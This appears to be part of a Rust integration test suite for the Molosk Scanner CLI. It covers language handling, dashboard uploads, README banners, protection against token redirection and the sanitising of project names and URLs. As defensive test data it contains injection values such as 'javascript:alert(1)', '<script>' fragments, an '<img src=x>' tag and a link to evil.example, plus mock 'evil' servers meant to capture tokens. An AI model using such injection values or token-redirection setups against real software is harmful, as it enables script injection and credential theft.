    assert!(out.contains("Uso:") && out.contains("Opções:") && out.contains("Pasta a analisar") && out.contains("--output <ARQUIVO>") && out.contains("--lang <IDIOMA>"), "{out}");

    // init, errors and warnings
    let proj = cfg.join("novo");
    std::fs::create_dir_all(&proj).unwrap();
    let (code, out, _) = run(molosk(&cfg).args(["--lang", "en", "init"]).arg(&proj));
    assert_eq!(code, 0);
    assert!(out.starts_with("Created "), "{out}");
    let text = std::fs::read_to_string(proj.join("molosk.toml")).unwrap();
    assert!(text.starts_with("# Molosk Scanner configuration") && text.contains("# lang = \"en\"") && text.contains("[gate]"));
    let (code, _, err) = run(molosk(&cfg).args(["--lang", "es", "init"]).arg(&proj));
    assert_eq!(code, 2);
    assert!(err.contains("molosk: error:") && err.contains("ya existe"), "{err}");
    let (code, _, _) = run(molosk(&cfg).args(["--lang", "es", "init", "--force"]).arg(&proj));
    assert_eq!(code, 0);
    assert!(std::fs::read_to_string(proj.join("molosk.toml")).unwrap().starts_with("# Configuración de Molosk Scanner"));
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline", "--lang", "es"]).arg(&proj));
    assert_eq!(code, 0, "the Spanish template is accepted by scan: {err}");

    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline", "--lang", "en"]).arg(cfg.join("nope")));
    assert_eq!(code, 3);
    assert!(err.contains("molosk: error: folder not found:"), "{err}");
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline", "--lang", "es", "--fail-on", "gravísimo"]).arg(&proj));
    assert_eq!(code, 2);
    assert!(err.contains("gravedad no válida"), "{err}");
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--upload", "--lang", "en"]).arg(&proj));
    assert_eq!(code, 2);
    assert!(err.contains("--upload needs a token"), "{err}");
    let (code, out, _) = run(molosk(&cfg).args(["logout", "--lang", "en"]));
    assert_eq!(code, 0);
    assert!(out.contains("There was no stored access."));
}

#[test]
fn upload_payload_does_not_depend_on_language() {
    let cfg = tmp("idiomas-envio");
    let m = mock();
    let dir = fixture("suspicious-node");
    let mut bodies = Vec::new();
    for (lang, sent) in [("pt-BR", "resultados enviados ao painel"), ("en", "results sent to the dashboard"), ("es", "resultados enviados al panel"), ("de", "/painel/analises/"), ("fr", "/painel/analises/"), ("zh-CN", "/painel/analises/")] {
        let (code, _, err) = run(molosk(&cfg).env("MOLOSK_OSV_URL", &m.url).args(["scan", "--upload", "--with-locations", "--lang", lang, "--server", &m.url, "--token", &token(), "--project", "p"]).arg(&dir));
        assert_eq!(code, 0, "{err}");
        assert!(err.contains(sent), "{lang}: {err}");
        let last = m.seen().into_iter().rfind(|r| r.path == "/api/v1/ingest").unwrap();
        let mut p: Value = serde_json::from_str(&last.body).unwrap();
        assert_eq!(p["schema"], "molosk.scan/1");
        for volatile in ["scannedAt", "durationMs"] {
            p.as_object_mut().unwrap().remove(volatile);
        }
        bodies.push(p);
    }
    assert!(bodies.iter().all(|b| *b == bodies[0]), "the molosk.scan/1 upload must not change with the language");
    assert!(bodies[0]["counts"]["byType"]["suspeita"].as_u64().unwrap() > 0);
    assert!(!bodies[0]["findings"].as_array().unwrap().is_empty());
}

// ---------- banners and README ----------

/// A project folder with one file, whose name decides what the fake dashboard answers.
struct Site {
    cfg: PathBuf,
    project: PathBuf,
    m: Mock,
}

impl Site {
    fn new(label: &str) -> Site {
        let cfg = tmp(label);
        let project = cfg.join("projeto");
        std::fs::create_dir_all(project.join("src")).unwrap();
        std::fs::write(project.join("src").join("main.py"), "print('oi')\n").unwrap();
        Site { cfg, project, m: mock() }
    }
    fn name(&self, n: &str) {
        std::fs::write(self.project.join("molosk.toml"), format!("project = \"{n}\"\n")).unwrap();
    }
    /// `molosk scan --upload` with more arguments.
    fn upload(&self, args: &[&str]) -> (i32, String, String) {
        run(molosk(&self.cfg).env("MOLOSK_OSV_URL", &self.m.url).env("MOLOSK_SERVER", &self.m.url).env("MOLOSK_TOKEN", token()).args(["scan", "--upload"]).args(args).arg(&self.project))
    }
    fn readme(&self, args: &[&str]) -> (i32, String, String) {
        run(molosk(&self.cfg).arg("readme").arg(&self.project).args(args))
    }
    fn text(&self) -> String {
        std::fs::read_to_string(self.project.join("README.md")).unwrap()
    }
    fn state(&self) -> Option<Value> {
        std::fs::read_to_string(self.project.join(".molosk").join("public-report.json")).ok().map(|t| serde_json::from_str(&t).unwrap())
    }
    fn file(&self, model: &str) -> bool {
        self.project.join(".molosk").join("banners").join(format!("molosk-{model}.svg")).exists()
    }
    /// How many times the scanner asked to open the public report.
    fn opened(&self) -> usize {
        self.m.requests.lock().unwrap().iter().filter(|r| r.path == "/api/v1/public-report").count()
    }
}

/// The default: with an upload, the public report is opened and the README shows the banner of the site.
#[test]
fn banner_of_the_site_is_the_default_with_an_upload() {
    let s = Site::new("site");
    s.name("novo");
    let (code, _, err) = s.upload(&["--banner", "vulns"]);
    assert_eq!(code, 0, "{err}");
    assert!(err.contains(&format!("relatório público: {PUBLIC_REPORT}")) && err.contains("--banner-local"), "{err}");
    assert_eq!(s.opened(), 1);
    {
        let requests = s.m.requests.lock().unwrap();
        let open = requests.iter().find(|r| r.path == "/api/v1/public-report").unwrap();
        assert_eq!(serde_json::from_str::<Value>(&open.body).unwrap(), json!({ "project": "novo" }), "only the name of the project goes");
        assert_eq!(open.auth.as_deref(), Some(format!("Bearer {}", token()).as_str()));
    }
    assert!(!s.file("vulns"), "nothing is drawn in the project");
    assert_eq!(s.state().unwrap(), json!({ "url": PUBLIC_REPORT, "badge": PUBLIC_BADGE, "drawn": ["summary", "grade", "ratings", "vulns"], "models": ["vulns"], "theme": "dark" }));

    let (code, _, err) = s.readme(&[]);
    assert_eq!(code, 0, "{err}");
    let banner = format!("<p align=\"center\">\n  <a href=\"{PUBLIC_REPORT}\"><img src=\"{PUBLIC_BADGE}?model=vulns\" alt=\"Molosk: vulnerabilidades das bibliotecas\"></a>\n</p>\n<!-- molosk:end -->");
    assert!(s.text().contains(&banner), "{}", s.text());
    // nothing changes on a second run, --model picks others and an explicit --link still wins
    assert_eq!(s.readme(&["--check"]).0, 0);
    assert_eq!(s.readme(&["--model", "summary,grade"]).0, 0);
    assert!(s.text().contains(&format!("{PUBLIC_BADGE}?model=summary\"")) && s.text().contains("?model=grade") && !s.text().contains("?model=vulns"), "{}", s.text());
    assert_eq!(s.readme(&["--link", "https://example.com/painel"]).0, 0);
    assert!(s.text().contains(r#"<a href="https://example.com/painel"><img src="https://"#) && !s.text().contains(&format!("href=\"{PUBLIC_REPORT}")), "{}", s.text());

    // what the site does not draw stays as a file of the project, with the same link
    let (code, _, err) = s.upload(&["--banner", "vulns,libs", "--banner-theme", "both"]);
    assert_eq!(code, 0, "{err}");
    assert!(s.file("libs") && s.file("libs-light") && !s.file("vulns"));
    assert_eq!(s.readme(&[]).0, 0);
    assert!(s.text().contains("?model=vulns&amp;theme=light") && s.text().contains(r#"<img src=".molosk/banners/molosk-libs.svg""#), "{}", s.text());
    assert_eq!(s.text().matches(&format!("href=\"{PUBLIC_REPORT}\"")).count(), 2);

    // a run with no news from the dashboard (a clean pipeline whose upload failed) keeps the banner of the site
    let before = s.text();
    std::fs::remove_file(s.project.join(".molosk").join("public-report.json")).unwrap();
    s.name("sem-resposta");
    let (code, _, err) = s.upload(&["--banner", "vulns"]);
    assert_eq!(code, 4, "{err}");
    assert!(err.contains("não foi possível abrir o relatório público"), "{err}");
    assert!(s.state().is_none());
    let (code, out, err) = s.readme(&["--model", "vulns"]);
    assert_eq!(code, 0, "{err}");
    assert!(out.contains("--local"), "{out}");
    assert_eq!(s.text(), before);
}

/// A repository where only a subfolder is scanned: the README at the root finds the report with `--scanned`.
#[test]
fn banner_of_the_site_when_a_subfolder_is_scanned() {
    let s = Site::new("subpasta");
    let api = s.project.join("api");
    std::fs::create_dir_all(&api).unwrap();
    std::fs::write(api.join("main.py"), "print('oi')\n").unwrap();
    let (code, _, err) = run(molosk(&s.cfg).env("MOLOSK_OSV_URL", &s.m.url).env("MOLOSK_SERVER", &s.m.url).env("MOLOSK_TOKEN", token()).args(["scan", "--upload", "--banner", "vulns"]).arg(&api));
    assert_eq!(code, 0, "{err}");
    assert_eq!(s.readme(&["--model", "vulns"]).0, 3, "nothing is known at the root");
    let (code, _, err) = s.readme(&["--scanned", "api"]);
    assert_eq!(code, 0, "{err}");
    assert!(s.text().contains(&format!("{PUBLIC_BADGE}?model=vulns\"")), "{}", s.text());
}

/// `--banner-local`: files of the project, no address of the site and no public report, whatever the dashboard says.
#[test]
fn banner_local_keeps_everything_in_the_project() {
    let s = Site::new("local");
    for name in ["novo", "publicado"] {
        s.name(name);
        let (code, _, err) = s.upload(&["--banner", "summary,vulns", "--banner-local"]);
        assert_eq!(code, 0, "{err}");
        assert_eq!(s.opened(), 0, "the public report was opened");
        assert!(s.file("summary") && s.file("vulns"));
        assert_eq!(s.state().unwrap(), json!({ "local": true }));
        assert_eq!(s.readme(&[]).0, 0);
        assert!(s.text().contains(r#"<img src=".molosk/banners/molosk-vulns.svg""#) && !s.text().contains("<a href=") && !s.text().contains("http"), "{}", s.text());
    }
    // the choice stays while no banner is asked for, even for a published project
    assert_eq!(s.upload(&[]).0, 0);
    assert_eq!(s.state().unwrap(), json!({ "local": true }));

    // back to the default, and `molosk readme --local` shows the files again
    assert_eq!(s.upload(&["--banner", "vulns"]).0, 0);
    assert_eq!(s.readme(&[]).0, 0);
    assert!(s.text().contains(PUBLIC_BADGE), "{}", s.text());
    assert_eq!(s.readme(&["--local"]).0, 0);
    assert!(!s.text().contains("http") && s.text().contains("molosk-summary.svg"), "{}", s.text());

    // with no upload there is nothing on the site: files, and nobody is asked anything
    let asked = s.opened();
    std::fs::remove_dir_all(s.project.join(".molosk")).unwrap();
    let (code, _, err) = run(molosk(&s.cfg).args(["scan", "--offline", "--banner", "grade"]).arg(&s.project));
    assert_eq!(code, 0, "{err}");
    assert!(s.file("grade") && s.state().is_none() && s.opened() == asked);
    // the flag is about banners: alone it is a usage error
    assert_eq!(run(molosk(&s.cfg).args(["scan", "--offline", "--banner-local"]).arg(&s.project)).0, 2);
}

/// The report the owner turned off stays off: the banners become files.
#[test]
fn banner_falls_back_to_files_when_the_report_is_off_or_the_dashboard_is_older() {
    let s = Site::new("desligado");
    s.name("novo");
    assert_eq!(s.upload(&["--banner", "vulns"]).0, 0);
    assert_eq!(s.readme(&[]).0, 0);
    assert!(s.text().contains(PUBLIC_BADGE));

    s.name("desligado");
    let (code, _, err) = s.upload(&["--banner", "vulns"]);
    assert_eq!(code, 0, "{err}");
    assert!(err.contains("foi desligado no painel") && !err.contains("relatório público: http"), "{err}");
    assert_eq!(s.state().unwrap(), json!({ "published": false }));
    assert_eq!(s.readme(&[]).0, 0);
    assert!(s.text().contains(r#"<img src=".molosk/banners/molosk-vulns.svg""#) && !s.text().contains("http"), "{}", s.text());

    // an older dashboard: files, linked to the public report only when the owner had published it
    s.name("antigo-privado");
    let (code, _, err) = s.upload(&["--banner", "grade"]);
    assert_eq!(code, 0, "{err}");
    assert!(err.contains("ainda não serve os banners"), "{err}");
    assert_eq!(s.readme(&["--model", "grade"]).0, 0);
    assert!(s.text().contains("molosk-grade.svg") && !s.text().contains("<a href="), "{}", s.text());
    s.name("antigo-publicado");
    assert_eq!(s.upload(&["--banner", "grade"]).0, 0);
    assert_eq!(s.readme(&[]).0, 0);
    assert!(s.text().contains(&format!(r#"<a href="{PUBLIC_REPORT}"><img src=".molosk/banners/molosk-grade.svg""#)), "{}", s.text());

    // an address that is not http(s) never reaches the state nor the README, wherever it comes from
    for name in ["antigo-ruim", "ruim"] {
        s.name(name);
        let (code, _, err) = s.upload(&["--banner", "vulns"]);
        assert_eq!(code, 0, "{err}");
        assert!(!err.contains("javascript:"), "{err}");
        assert_eq!(s.state().unwrap(), json!({ "published": false }));
    }
    for state in [r#"{"url":"javascript:alert(1)"}"#, r#"{"url":"https://x.test/r/1","badge":"javascript:alert(1)","drawn":["vulns"]}"#, r#"{"url":"https://x.test/\"><script>","badge":"https://x.test/\"><script>","drawn":["vulns"]}"#, "isto não é JSON"] {
        std::fs::write(s.project.join(".molosk").join("public-report.json"), state).unwrap();
        assert_eq!(s.readme(&["--model", "vulns"]).0, 0);
        assert!(!s.text().contains("javascript:") && !s.text().contains("<script>"), "{}", s.text());
    }
}

/// Without --banner nothing is opened; a report that is already public is used by `molosk readme`.
#[test]
fn an_upload_without_banners_never_opens_the_public_report() {
    let s = Site::new("sem-banner");
    s.name("novo");
    let (code, _, err) = s.upload(&[]);
    assert_eq!(code, 0, "{err}");
    assert!(s.opened() == 0 && s.state().is_none() && !err.contains("relatório público"), "{err}");

    s.name("publicado");
    let (code, _, err) = s.upload(&[]);
    assert_eq!(code, 0, "{err}");
    assert!(err.contains(&format!("relatório público: {PUBLIC_REPORT}")), "{err}");
    assert_eq!(s.opened(), 0);
    assert_eq!(s.readme(&[]).0, 0);
    assert!(s.text().contains(&format!("{PUBLIC_BADGE}?model=vulns\"")), "{}", s.text());

    // closed later in the dashboard: the README stops pointing to it
    s.name("novo");
    assert_eq!(s.upload(&[]).0, 0);
    assert_eq!(s.state().unwrap(), json!({ "published": false }));
    // without --upload the state is left alone
    s.name("publicado");
    assert_eq!(s.upload(&[]).0, 0);
    let kept = s.state();
    assert_eq!(run(molosk(&s.cfg).args(["scan", "--offline"]).arg(&s.project)).0, 0);
    assert_eq!(s.state(), kept);
}

#[test]
fn banners_and_readme_block() {
    let cfg = tmp("banners");
    let project = cfg.join("projeto");
    std::fs::create_dir_all(&project).unwrap();
    let dir = project.join(".molosk").join("banners");
    let summary = cfg.join("resumo.md");
    let report = cfg.join("molosk.json");

    // scan writes the banners and the summary, besides the report
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline", "--format", "json", "--banner", "summary,vulns", "--banner", "code", "--banner-theme", "both"]).arg("--banner-dir").arg(&dir).arg("--summary").arg(&summary).arg("-o").arg(&report).arg(fixture("suspicious-node")));
    assert_eq!(code, 0, "{err}");
    assert!(err.contains("6 banner(s)"), "{err}");
    let mut names: Vec<String> = std::fs::read_dir(&dir).unwrap().map(|e| e.unwrap().file_name().to_string_lossy().into_owned()).collect();
    names.sort();
    assert_eq!(names, ["molosk-code-light.svg", "molosk-code.svg", "molosk-summary-light.svg", "molosk-summary.svg", "molosk-vulns-light.svg", "molosk-vulns.svg"]);
    let card = std::fs::read_to_string(dir.join("molosk-summary.svg")).unwrap();
    assert!(card.starts_with("<svg ") && card.contains("suspicious-node") && card.contains("Suspeita") && !card.contains("<script"));
    // the banners carry nothing from the code: no file name, no library name, no snippet
    let r: Value = serde_json::from_str(&std::fs::read_to_string(&report).unwrap()).unwrap();
    for svg in names.iter().map(|n| std::fs::read_to_string(dir.join(n)).unwrap()) {
        for f in r["findings"].as_array().unwrap() {
            assert!(!svg.contains(f["file"].as_str().unwrap()), "project file in the banner");
        }
        for d in r["dependencies"].as_array().unwrap() {
            assert!(!svg.contains(&format!(">{}<", d["name"].as_str().unwrap())), "library name in the banner");
        }
    }
    let md = std::fs::read_to_string(&summary).unwrap();
    assert!(md.starts_with("## Molosk · suspicious-node") && md.contains("| Suspeita |"), "{md}");
    // a failed gate does not prevent the banners: they show the result as it is
    let (code, _, _) = run(molosk(&cfg).args(["scan", "--offline", "--fail-on", "minor", "--banner", "grade"]).arg("--banner-dir").arg(cfg.join("gate")).arg(fixture("suspicious-node")));
    assert_eq!(code, 1);
    assert!(cfg.join("gate").join("molosk-grade.svg").is_file());

    // README: the first run creates the block, the second changes nothing
    std::fs::write(project.join("README.md"), "# Projeto\n\nTexto que já existia.\n").unwrap();
    let (code, out, err) = run(molosk(&cfg).arg("readme").arg(&project));
    assert_eq!(code, 0, "{err}");
    assert!(out.contains("bloco do Molosk atualizado (3 banner(s))"), "{out}");
    let first = std::fs::read_to_string(project.join("README.md")).unwrap();
    assert!(first.starts_with("# Projeto\n\n<!-- molosk:start -->\n") && first.ends_with("<!-- molosk:end -->\n\nTexto que já existia.\n"), "{first}");
    assert!(first.contains(r#"<source media="(prefers-color-scheme: light)" srcset=".molosk/banners/molosk-summary-light.svg"><img src=".molosk/banners/molosk-summary.svg""#), "{first}");
    assert!(!first.contains('\\'), "path with a backslash in the README");
    let stamp = std::fs::metadata(project.join("README.md")).unwrap().modified().unwrap();
    let (code, out, _) = run(molosk(&cfg).arg("readme").arg(&project));
    assert_eq!(code, 0);
    assert!(out.contains("nada a gravar"), "{out}");
    assert_eq!(std::fs::read_to_string(project.join("README.md")).unwrap(), first);
    assert_eq!(std::fs::metadata(project.join("README.md")).unwrap().modified().unwrap(), stamp, "the file was rewritten without changes");
    let (code, _, _) = run(molosk(&cfg).arg("readme").arg(&project).arg("--check"));
    assert_eq!(code, 0);

    // choosing models and the click target changes only the block; --check reports without writing
    let (code, out, _) = run(molosk(&cfg).arg("readme").arg(&project).args(["--model", "vulns", "--link", "https://app.molosk.com/painel", "--check"]));
    assert_eq!(code, 1, "{out}");
    assert_eq!(std::fs::read_to_string(project.join("README.md")).unwrap(), first);
    let (code, _, _) = run(molosk(&cfg).arg("readme").arg(&project).args(["--model", "vulns", "--link", "https://app.molosk.com/painel"]));
    assert_eq!(code, 0);
    let second = std::fs::read_to_string(project.join("README.md")).unwrap();
    assert!(second.contains(r#"<a href="https://app.molosk.com/painel">"#) && !second.contains("molosk-summary") && second.ends_with("\n\nTexto que já existia.\n"));
    // without a README, one is created
    std::fs::remove_file(project.join("README.md")).unwrap();
    let (code, _, _) = run(molosk(&cfg).arg("readme").arg(&project));
    assert_eq!(code, 0);
    assert!(std::fs::read_to_string(project.join("README.md")).unwrap().starts_with("# projeto\n\n<!-- molosk:start -->"));

    // usage errors
    let (code, _, err) = run(molosk(&cfg).arg("readme").arg(&project).args(["--model", "hero"]));
    assert_eq!(code, 3, "{err}");
    assert!(err.contains("hero"));
    let (code, _, _) = run(molosk(&cfg).arg("readme").arg(&project).args(["--link", "javascript:alert(1)"]));
    assert_eq!(code, 2);
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline", "--banner", "reputacao"]).arg(fixture("clean")));
    assert_eq!(code, 2);
    assert!(err.contains("modelo de banner desconhecido"), "{err}");
    let (code, _, _) = run(molosk(&cfg).args(["scan", "--offline", "--banner", "grade", "--banner-theme", "rosa"]).arg(fixture("clean")));
    assert_eq!(code, 2);

    // molosk banner: the same banners from the JSON report, in another language
    let again = cfg.join("de-novo");
    let (code, _, err) = run(molosk(&cfg).args(["--lang", "en", "banner", "--model", "all", "--no-date"]).arg("--from").arg(&report).arg("--dir").arg(&again));
    assert_eq!(code, 0, "{err}");
    assert!(err.contains("7 banner(s)"), "{err}");
    let en = std::fs::read_to_string(again.join("molosk-vulns.svg")).unwrap();
    assert!(en.contains("Vulnerabilities") && en.contains("not checked"), "{en}");
    let hero = std::fs::read_to_string(again.join("molosk-hero.svg")).unwrap();
    let day: String = r["scannedAt"].as_str().unwrap().chars().take(10).collect();
    assert!(hero.contains("GUARDED BY MOLOSK") && !hero.contains(&day), "no date with --no-date");
    assert!(std::fs::read_to_string(dir.join("molosk-summary.svg")).unwrap().contains(&format!("{}/{}/{}", &day[8..], &day[5..7], &day[..4])), "date included by default");
    // the same report yields the same files: nothing is rewritten
    let (_, _, err) = run(molosk(&cfg).args(["--lang", "en", "banner", "--no-date"]).arg("--from").arg(&report).arg("--dir").arg(&again));
    assert!(err.contains("(0 changed)"), "{err}");
    let (code, _, _) = run(molosk(&cfg).args(["--lang", "es", "banner", "--model", "libs"]).arg("--from").arg(&report).arg("--dir").arg(&again));
    assert_eq!(code, 0);
    assert!(std::fs::read_to_string(again.join("molosk-libs.svg")).unwrap().contains("Bibliotecas"));
    let (code, out, _) = run(molosk(&cfg).args(["banner", "--list"]));
    assert_eq!(code, 0);
    for name in ["hero", "summary", "grade", "ratings", "vulns", "libs", "code"] {
        assert!(out.lines().any(|l| l.starts_with(name)), "{name} missing from the list");
    }
    let (code, _, _) = run(molosk(&cfg).arg("banner"));
    assert_eq!(code, 2);
    std::fs::write(cfg.join("outro.json"), "{\"schema\":\"x\"}").unwrap();
    let (code, _, _) = run(molosk(&cfg).arg("banner").arg("--from").arg(cfg.join("outro.json")));
    assert_eq!(code, 2);
}

// ---------- where the token goes ----------

/// A small project whose molosk.toml may name a dashboard.
fn project_pointing_to(base: &Path, server: Option<&str>) -> PathBuf {
    let project = base.join("projeto");
    std::fs::create_dir_all(project.join("src")).unwrap();
    std::fs::write(project.join("src").join("main.py"), "print('oi')\n").unwrap();
    match server {
        Some(s) => std::fs::write(project.join("molosk.toml"), format!("server = \"{s}\"\n")).unwrap(),
        None => {
            let _ = std::fs::remove_file(project.join("molosk.toml"));
        }
    }
    project
}

#[test]
fn project_file_cannot_redirect_the_token() {
    let cfg = tmp("destino");
    let (good, evil) = (mock(), mock());
    let project = project_pointing_to(&cfg, Some(&evil.url));
    let other_token = format!("mlk_{}", "Zz9".repeat(13) + "Q");
    let scan = |c: &mut Command, extra: &[&str]| run(c.env("MOLOSK_OSV_URL", &good.url).args(["scan", "--upload"]).args(extra).arg(&project));
    let ingests = |m: &Mock| m.count("POST", "/api/v1/ingest");

    // the victim is logged in to the good dashboard
    let (code, _, err) = run_with_stdin(molosk(&cfg).args(["login", "--server", &good.url]), &format!("{}\n", token()));
    assert_eq!(code, 0, "{err}");

    // 1. stored token + molosk.toml pointing elsewhere: refused before anything is sent
    let (code, _, err) = scan(&mut molosk(&cfg), &[]);
    assert_eq!(code, 2, "{err}");
    assert!(err.contains("molosk.toml") && err.contains(&evil.url) && err.contains(&good.url) && err.contains("--server"), "{err}");
    assert!(!err.contains(&token()), "the token is never shown");
    assert!(evil.seen().is_empty(), "the other server was contacted: {:?}", evil.seen());
    assert_eq!(ingests(&good), 0);

    // 2. stored token + --server (or MOLOSK_SERVER) naming another server: the stored token stays with its own server
    let (code, _, err) = scan(&mut molosk(&cfg), &["--server", &evil.url]);
    assert_eq!(code, 2, "{err}");
    assert!(err.contains("molosk login --server"), "{err}");
    let (code, _, _) = scan(molosk(&cfg).env("MOLOSK_SERVER", &evil.url), &[]);
    assert_eq!(code, 2);
    assert!(evil.seen().is_empty(), "{:?}", evil.seen());

    // 3. stored token + explicit server that is the login's: sent there, whatever molosk.toml says
    let (code, _, err) = scan(&mut molosk(&cfg), &["--server", &good.url]);
    assert_eq!(code, 0, "{err}");
    assert_eq!(ingests(&good), 1);

    // 4. token by environment without a server: the login's server is the trusted one, molosk.toml still cannot redirect
    let (code, _, err) = scan(molosk(&cfg).env("MOLOSK_TOKEN", &other_token), &[]);
    assert_eq!(code, 2, "{err}");
    assert!(err.contains("molosk.toml"), "{err}");
    assert!(evil.seen().is_empty(), "{:?}", evil.seen());

    // 5. CI: MOLOSK_TOKEN + MOLOSK_SERVER by environment win over molosk.toml
    let (code, _, err) = scan(molosk(&cfg).env("MOLOSK_TOKEN", token()).env("MOLOSK_SERVER", &good.url), &[]);
    assert_eq!(code, 0, "{err}");
    assert_eq!(ingests(&good), 2);
    assert!(evil.seen().is_empty(), "{:?}", evil.seen());

    // 6. molosk.toml naming the same server as the login is fine (it is only a check)
    project_pointing_to(&cfg, Some(&format!("{}/", good.url.to_uppercase().replace("HTTP", "http"))));
    let (code, _, err) = scan(&mut molosk(&cfg), &[]);
    assert_eq!(code, 0, "{err}");
    assert_eq!(ingests(&good), 3);

    // 7. token by environment, no server by environment, no molosk.toml server: goes to the login's server with that token
    project_pointing_to(&cfg, None);
    let (code, _, _) = scan(molosk(&cfg).env("MOLOSK_TOKEN", &other_token), &[]);
    assert_eq!(code, 4, "the mock rejects the other token");
    let last = good.seen().into_iter().rfind(|r| r.path == "/api/v1/ingest").unwrap();
    assert_eq!(last.auth.as_deref(), Some(format!("Bearer {other_token}").as_str()));

    // 8. no login at all: a token by environment never follows molosk.toml
    project_pointing_to(&cfg, Some(&evil.url));
    assert_eq!(run(molosk(&cfg).arg("logout")).0, 0);
    let (code, _, err) = scan(molosk(&cfg).env("MOLOSK_TOKEN", token()), &[]);
    assert_eq!(code, 2, "{err}");
    assert!(err.contains("molosk.toml") && err.contains("https://app.molosk.com"), "{err}");
    // ... and with no token at all there is nothing to send
    let (code, _, err) = scan(&mut molosk(&cfg), &[]);
    assert_eq!(code, 2);
    assert!(err.contains("--upload precisa de um token"), "{err}");
    assert!(evil.seen().is_empty(), "{:?}", evil.seen());

    // 9. the explicit choice of whoever runs the command is respected: --server + --token go where they say
    let (code, _, _) = scan(&mut molosk(&cfg), &["--server", &evil.url, "--token", &token()]);
    assert_eq!(code, 0);
    assert_eq!(ingests(&evil), 1);
}

#[test]
fn clear_text_http_only_for_this_machine() {
    let cfg = tmp("http");
    let project = project_pointing_to(&cfg, None);
    for server in ["http://molosk.invalid", "http://localhost.molosk.invalid", "http://127.0.0.1@molosk.invalid", "http://molosk.invalid/://localhost"] {
        let (code, _, err) = run(molosk(&cfg).args(["scan", "--upload", "--server", server, "--token", &token()]).arg(&project));
        assert_eq!(code, 2, "{server}: {err}");
        assert!(err.contains("http://") || err.contains("inválido"), "{err}");
        let (code, _, _) = run(molosk(&cfg).env("MOLOSK_SERVER", server).env("MOLOSK_TOKEN", token()).args(["scan", "--upload"]).arg(&project));
        assert_eq!(code, 2, "{server} by environment");
        let (code, _, _) = run(molosk(&cfg).args(["login", "--server", server, "--token", &token()]));
        assert_eq!(code, 2, "login {server}");
    }
    assert!(!cfg.join("config.toml").exists());
}

#[test]
fn token_does_not_follow_a_redirect() {
    let cfg = tmp("redirect");
    let (first, second) = (mock(), mock());
    let project = project_pointing_to(&cfg, None);
    let port = second.url.rsplit(':').next().unwrap();
    let server = format!("{}/redirect-to/{port}", first.url);

    let (code, _, err) = run(molosk(&cfg).env("MOLOSK_OSV_URL", &first.url).args(["scan", "--upload", "--server", &server, "--token", &token()]).arg(&project));
    assert_eq!(code, 4, "{err}");
    assert!(err.contains("307") && err.contains("redirecionamento"), "{err}");
    let (code, _, err) = run(molosk(&cfg).args(["login", "--server", &server, "--token", &token()]));
    assert_eq!(code, 4, "{err}");
    assert!(!cfg.join("config.toml").exists());
    // the redirecting server was asked; the destination never heard of it: no token, no body
    assert_eq!(first.count("POST", "/redirect-to/"), 1);
    assert_eq!(first.count("GET", "/redirect-to/"), 1);
    assert!(second.seen().is_empty(), "the redirect was followed: {:?}", second.seen());
}

#[test]
fn login_reads_the_token_without_exposing_it() {
    let cfg = tmp("login-stdin");
    let m = mock();
    // from the standard input: nothing in the arguments, no warning
    let (code, out, err) = run_with_stdin(molosk(&cfg).args(["login", "--server", &m.url]), &format!("  {}\r\nignored\n", token()));
    assert_eq!(code, 0, "{err}");
    assert!(out.contains("Ana <ana@example.com>") && !err.contains("aviso"), "{out}{err}");
    assert!(std::fs::read_to_string(cfg.join("config.toml")).unwrap().contains(&token()));
    assert!(!out.contains(&token()) && !err.contains(&token()), "the token is never printed");
    assert_eq!(run(molosk(&cfg).arg("logout")).0, 0);

    // from the environment: no warning either
    let (code, _, err) = run_with_stdin(molosk(&cfg).env("MOLOSK_TOKEN", token()).args(["login", "--server", &m.url]), "");
    assert_eq!(code, 0, "{err}");
    assert!(!err.contains("aviso"), "{err}");

    // --token still works, with a warning about the shell history and the process list
    let (code, _, err) = run_with_stdin(molosk(&cfg).args(["login", "--server", &m.url, "--token", &token()]), "");
    assert_eq!(code, 0, "{err}");
    assert!(err.contains("aviso") && err.contains("histórico") && err.contains("MOLOSK_TOKEN"), "{err}");

    // nothing given: usage error, not a hang
    let (code, _, err) = run_with_stdin(molosk(&cfg).args(["login", "--server", &m.url]), "");
    assert_eq!(code, 2, "{err}");
    assert!(err.contains("nenhum token"), "{err}");
    let (code, _, _) = run_with_stdin(molosk(&cfg).args(["login", "--server", &m.url]), "abc\n");
    assert_eq!(code, 2, "invalid token format");
}

// ---------- what is written, and where ----------

#[test]
fn project_name_is_one_plain_line_everywhere() {
    let cfg = tmp("nome");
    let project = project_pointing_to(&cfg, None);
    // TOML escapes: line breaks, a control character and Markdown/HTML in the name
    std::fs::write(project.join("molosk.toml"), "project = \"nome\\r\\n# Injetado\\u0007 [x](http://evil.example) <img src=x>\"\n").unwrap();
    let summary = cfg.join("resumo.md");
    let report = cfg.join("molosk.json");
    let (code, _, err) = run(molosk(&cfg).args(["scan", "--offline", "--format", "json", "--banner", "grade,summary"]).arg("--summary").arg(&summary).arg("-o").arg(&report).arg(&project));
    assert_eq!(code, 0, "{err}");
    let clean = "nome # Injetado [x](http://evil.example) <img src=x>";
    let r: Value = serde_json::from_str(&std::fs::read_to_string(&report).unwrap()).unwrap();
    assert_eq!(r["project"]["name"], clean);

    let md = std::fs::read_to_string(&summary).unwrap();
    assert_eq!(md.lines().next().unwrap(), "## Molosk · nome # Injetado \\[x\\](http://evil.example) &lt;img src=x&gt;");
    assert!(!md.contains("<img") && !md.contains("\n# Injetado"), "{md}");
    for name in ["molosk-grade.svg", "molosk-summary.svg"] {
        let svg = std::fs::read_to_string(project.join(".molosk").join("banners").join(name)).unwrap();
        assert!(svg.contains("nome # Injetado") && !svg.contains("<img") && !svg.chars().any(|c| c.is_control() && c != '\n'), "{name}");
        assert_eq!(svg.trim_end().lines().count(), 1, "{name}: the name broke the line");
    }
    // a report written by hand goes through the same cleaning in `molosk banner`
    let mut forged = r.clone();
    forged["project"]["name"] = json!("a\nb\u{1b}[31m");
    std::fs::write(&report, forged.to_string()).unwrap();
    let out = cfg.join("fora");
    let (code, _, err) = run(molosk(&cfg).arg("banner").arg("--from").arg(&report).args(["--model", "grade"]).arg("--dir").arg(&out).arg("--summary").arg(&summary));
    assert_eq!(code, 0, "{err}");
    assert!(std::fs::read_to_string(&summary).unwrap().starts_with("## Molosk · a b \\[31m\n"));

